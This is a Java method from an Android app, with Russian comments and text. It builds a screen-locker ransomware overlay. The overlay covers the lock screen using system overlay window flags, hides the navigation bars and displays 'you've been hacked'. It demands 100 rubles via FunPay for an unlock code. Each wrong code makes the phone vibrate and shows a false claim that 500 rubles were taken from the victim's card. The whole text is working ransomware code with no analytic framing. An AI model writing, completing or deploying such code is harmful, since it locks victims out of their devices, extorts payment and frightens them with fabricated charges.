private void showLockOverlay() {
    if (lockView != null) return;

    // Пытаемся использовать системный тип окна, чтобы перекрыть экран блокировки
    int windowType;
    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
        windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
    } else {
        windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
    }

    WindowManager.LayoutParams params = new WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            windowType,
            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN | 
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
            WindowManager.LayoutParams.FLAG_FULLSCREEN |
            WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED | // Показывать на экране блокировки
            WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD, // Скрыть стандартный экран блокировки
            PixelFormat.TRANSLUCENT);

    params.gravity = Gravity.TOP | Gravity.START;

    LinearLayout layout = new LinearLayout(this);
    layout.setOrientation(LinearLayout.VERTICAL);
    layout.setBackgroundColor(0xFF000000);
    layout.setPadding(60, 150, 60, 60);
    layout.setGravity(Gravity.CENTER_HORIZONTAL);

    TextView title = new TextView(this);
    title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
    title.setTextSize(30);
    title.setTextColor(0xFFFF0000);
    title.setGravity(Gravity.CENTER);
    title.setPadding(0, 0, 0, 50);

    TextView ransomText = new TextView(this);
    ransomText.setText("Чтобы получить код разблокировки, оплати 100 рублей на FunPay.\n\nКод придет после оплаты.");
    ransomText.setTextSize(18);
    ransomText.setTextColor(0xFFFFFFFF);
    ransomText.setGravity(Gravity.CENTER);
    ransomText.setPadding(0, 0, 0, 50);

    EditText input = new EditText(this);
    input.setHint("Введи код");
    input.setTextColor(0xFFFFFFFF);
    input.setHintTextColor(0xFFAAAAAA);
    input.setGravity(Gravity.CENTER);

    Button btn = new Button(this);
    btn.setText("РАЗБЛОКИРОВАТЬ");

    layout.addView(title);
    layout.addView(ransomText);
    layout.addView(input);
    layout.addView(btn);

    btn.setOnClickListener(v -> {
        try {
            String entered = input.getText().toString().trim();
            
            if (entered.isEmpty()) {
                Toast.makeText(this, "Введи код!", Toast.LENGTH_SHORT).show();
                return;
            }

            if (entered.equals(password)) {
                isLocked = false;
                if (windowManager != null && lockView != null) {
                    windowManager.removeView(lockView);
                    lockView = null;
                }
            } else {
                input.setText("");
                try {
                    startVibration();
                } catch (Exception ex) {}
                Toast.makeText(this, "ОШИБКА! С вашей карты списано 500 руб.", Toast.LENGTH_LONG).show();
            }
        } catch (Exception e) {
            Toast.makeText(this, "Ошибка: " + e.getMessage(), Toast.LENGTH_LONG).show();
        }
    });

    lockView = layout;
    try {
        windowManager.addView(lockView, params);
        
        lockView.setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
        );
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            params.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
            windowManager.updateViewLayout(lockView, params);
        }
        
    } catch (Exception e) {
        e.printStackTrace();
    }
}
